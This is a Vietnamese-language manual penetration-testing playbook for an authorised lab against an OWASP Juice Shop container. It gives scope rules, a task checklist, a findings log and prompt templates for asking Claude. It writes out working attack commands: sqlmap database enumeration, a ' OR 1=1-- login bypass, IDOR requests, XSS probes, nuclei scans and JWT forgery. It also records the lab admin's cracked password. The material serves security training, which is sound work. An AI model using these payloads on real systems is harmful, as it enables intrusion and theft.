# Playbook pentest thủ công — "bộ não trên giấy"

> Thay cho tầng bộ não AI (container langgraph) của Decepticon. Anh tự đóng vai
> orchestrator; file này giữ **kế hoạch**, **công thức theo chuyên môn** và **sổ ghi nhớ**.
> Khi cần suy luận sâu → paste một đoạn cho Claude (mẫu prompt ở mục 5).
>
> **Quy tắc:** chỉ tấn công hệ thống của chính mình hoặc có văn bản ủy quyền.
> Trong lab này target = container `target` (Juice Shop, cổng 3000), mạng nội bộ không ra Internet.

---

## 0. Phạm vi (RoE) — tự khai trước khi bắt đầu

| Mục | Giá trị |
|---|---|
| Target được phép | `target` (http://target:3000) |
| Cổng được phép | 3000 |
| Ngoài phạm vi | mọi host khác, mọi cổng khác |
| Thời gian | <ghi ngày/giờ> |

> Không gõ lệnh ra ngoài danh sách trên. Mạng `lab-net` là `internal` nên cũng không thể lỡ tay đụng Internet.

---

## 1. Bảng kế hoạch (OPPLAN thủ công)

Đánh dấu `[x]` khi xong, `[~]` khi đang làm, để trống khi chưa. Làm theo thứ tự phụ thuộc.

- [ ] **A1. Recon** — xác định công nghệ, cổng, dịch vụ
- [ ] **A2. Liệt kê bề mặt web** — thư mục/endpoint ẩn, file lộ
- [ ] **A3. Lập bản đồ API** — các route REST, tham số nhận input
- [ ] **A4. Kiểm Injection** — SQLi, NoSQLi trên tham số tìm được (cần A3)
- [ ] **A5. Kiểm xác thực** — login bypass, JWT, reset mật khẩu (cần A3)
- [ ] **A6. Kiểm phân quyền** — IDOR, truy cập tài nguyên người khác (cần A5)
- [ ] **A7. Kiểm client-side** — XSS, lộ thông tin trong JS
- [ ] **A8. Tổng hợp & báo cáo** — điền mục 4, xếp mức độ

> "Frontier" = những mục chưa làm mà đã đủ điều kiện phụ thuộc. Mỗi lượt chọn 1 mục trong frontier.

---

## 2. Công thức theo chuyên môn (vai "specialist")

Vào sandbox trước: `docker compose exec sandbox bash`. Mọi lệnh nhắm `target`.

### A1 — Recon
```bash
nmap -sV -p- --min-rate 2000 target          # mở cổng + phiên bản dịch vụ
whatweb -a 3 http://target:3000              # fingerprint framework/thư viện
curl -sI http://target:3000                  # header: Server, X-Powered-By, CSP...
```

### A2 — Liệt kê bề mặt web
```bash
gobuster dir -u http://target:3000 -w /usr/share/wordlists/dirb/common.txt -t 20
curl -s http://target:3000/robots.txt
curl -s http://target:3000/ftp/              # Juice Shop: thư mục file hay lộ
```

### A3 — Lập bản đồ API
```bash
# Xem các route REST qua traffic/HTML; thử các endpoint điển hình:
curl -s "http://target:3000/rest/products/search?q=a" | head -c 300
curl -s "http://target:3000/api/Products" | head -c 300
curl -s "http://target:3000/rest/user/whoami"
# Ghi lại MỌI tham số nhận input (q, id, email...) -> đầu vào cho A4/A5.
```

### A4 — Injection (SQLi / NoSQLi)
```bash
# Thăm dò nhanh bằng tay: nhét dấu nháy xem query có vỡ
curl -s "http://target:3000/rest/products/search?q='"
# Tự động hóa bằng sqlmap (dùng tham số tìm ở A3)
sqlmap -u "http://target:3000/rest/products/search?q=a" --batch --level 2 --risk 2 --dbs
sqlmap -u "http://target:3000/rest/products/search?q=a" --batch -D <db> --tables
```

### A5 — Xác thực (auth / JWT)
```bash
# Login bypass bằng SQLi (payload email = ' OR 1=1--)
cat > /tmp/login.json <<'JSON'
{"email":"' OR 1=1--","password":"x"}
JSON
curl -s -X POST http://target:3000/rest/user/login \
  -H "Content-Type: application/json" --data @/tmp/login.json
# Lấy token -> giải mã payload JWT (phần giữa, base64url) để xem role/email/hash.
```

### A6 — Phân quyền (IDOR)
```bash
# Dùng token hợp lệ, đổi id tài nguyên để xem có đọc được của người khác không
TOKEN="<dán token>"
curl -s http://target:3000/api/Baskets/1 -H "Authorization: Bearer $TOKEN"
curl -s http://target:3000/api/Baskets/2 -H "Authorization: Bearer $TOKEN"   # của người khác?
```

### A7 — Client-side (XSS, lộ info trong JS)
```bash
# Thử phản chiếu input vào trang (reflected XSS) qua tham số tìm kiếm
curl -s "http://target:3000/rest/products/search?q=<script>alert(1)</script>" | grep -o '<script>alert(1)</script>' || echo "không phản chiếu thô"
# Tải JS chính, soi key/endpoint lộ
curl -s http://target:3000/main.js 2>/dev/null | grep -iE 'api|key|secret|token' | head
```

### Tool web nâng cao (bộ bổ sung)

```bash
# --- Recon nâng cao: liệt kê host sống + crawl bề mặt (thay cho curl tay ở A2/A3) ---
# httpx (lệnh trong Kali: httpx-toolkit) — probe target, xem tiêu đề/tech/status
echo "http://target:3000" | httpx-toolkit -silent -title -tech-detect -status-code
# katana PLAIN — crawl HTML + bóc endpoint trong JS (main.js, chunk...). Chạy tốt, dùng cái này.
katana -u http://target:3000 -nc -silent | tee /workspace/urls.txt
# Render SPA/DOM (Angular) để soi bằng mắt: chromium headless (as root cần --no-sandbox)
chromium --headless --no-sandbox --disable-gpu --dump-dom http://target:3000 | less
# subfinder dùng khi target có domain thật (lab nội bộ không có subdomain nên bỏ qua)
# (katana -headless kén chromium trong container; nếu 0 endpoint thì cứ dùng bản plain ở trên)

# --- Quét lỗ theo template: độ phủ "nhiều case" nhất (A4/A8) ---
# Kho template nạp sẵn ở /opt/nuclei-templates lúc build (runtime chặn egress).
# -t: trỏ vào kho đó · -duc: tắt kiểm tra cập nhật (khỏi cố gọi mạng)
nuclei -u http://target:3000 -t /opt/nuclei-templates -duc
nuclei -u http://target:3000 -t /opt/nuclei-templates -duc -severity critical,high  # chỉ lỗ nặng

# --- XSS động (A7): dalfox v3 (bản Rust trên Kali) ---
# Cú pháp v3: dalfox url <URL>  (KHÔNG còn --skip-bav). -S = chỉ in POC.
dalfox url "http://target:3000/rest/products/search?q=test" -S
# hoặc quét theo danh sách URL katana vừa lấy:
dalfox file /workspace/urls.txt -S

# --- JWT (A5): phân tích / kiểm alg:none / thử giả mạo ---
jwt_tool <dán_token>                 # xem claims + kiểm nhanh
jwt_tool <dán_token> -T              # chế độ nghịch (thử đổi claim/alg)
```

> Chromium trong container chạy non-root: nếu gọi trực tiếp cần thêm `--no-sandbox`
> (katana/dalfox tự xử lý qua biến `CHROMIUM_PATH`). Template nuclei được đóng vào image
> lúc build — muốn cập nhật phải build lại ở máy có mạng, vì runtime egress bị chặn.

### Dọn dẹp giữa các lần
```bash
exit                      # ra khỏi sandbox
docker compose down -v    # xóa cả volume -> không rò dữ liệu lần sau
```

---

## 3. Nhật ký phát hiện (vai "KG" — sổ ghi nhớ)

Mỗi phát hiện một dòng. "Bằng chứng" = lệnh + output ngắn để tái lập.

| ID | Loại | Vị trí | Bằng chứng (tóm tắt) | Mức độ | Cách vá |
|----|------|--------|----------------------|--------|---------|
| F1 | SQLi login bypass | POST /rest/user/login | `' OR 1=1--` → trả JWT admin | Critical | parameterized query |
| F2 |  |  |  |  |  |
| F3 |  |  |  |  |  |

**Dữ liệu thu được** (creds, token, hash — chỉ ghi tham chiếu, đừng dán thứ nhạy cảm thật):
- admin@juice-sh.op · role admin · pwd MD5 `0192...b500` (= "admin123")

---

## 4. Xếp mức độ (gợi ý nhanh)

- **Critical** — chiếm quyền admin / RCE / đọc toàn bộ dữ liệu (vd SQLi login bypass).
- **High** — lộ dữ liệu nhạy cảm, IDOR diện rộng, auth yếu.
- **Medium** — XSS, lộ cấu hình, thiếu header bảo mật.
- **Low** — rò thông tin phiên bản, lỗi cấu hình nhỏ.

---

## 5. Mẫu prompt gọi Claude khi cần (tầng "suy luận" theo yêu cầu)

Dùng khi bí — paste **chỉ đoạn cần thiết**, không paste dữ liệu thật nhạy cảm.

- **Phân tích output + gợi bước kế:**
  > "Đây là output `nmap`/`sqlmap`/`gobuster` trên lab của tôi: <dán>. Phân tích và gợi ý mục tiêu tiếp theo + lệnh cụ thể."

- **Giải thích một lỗ hổng + cách khai thác an toàn trong lab:**
  > "Endpoint này nhận tham số `q`. Giải thích hướng kiểm SQLi/NoSQLi và các payload nên thử theo thứ tự."

- **Dựng payload / giải mã:**
  > "Giải mã JWT này và cho biết role + có thể giả mạo không: <dán token>."

- **Viết lại thành báo cáo:**
  > "Từ bảng findings này: <dán mục 3>, viết báo cáo pentest ngắn gồm mô tả, tác động, cách vá."

> Lưu ý rò rỉ: mỗi lần paste cho Claude là một lần dữ liệu đi tới provider — nhưng **anh kiểm soát hoàn toàn** dán gì, khác hẳn bộ não tự động gửi mọi thứ. Với lab dữ liệu giả thì an toàn.
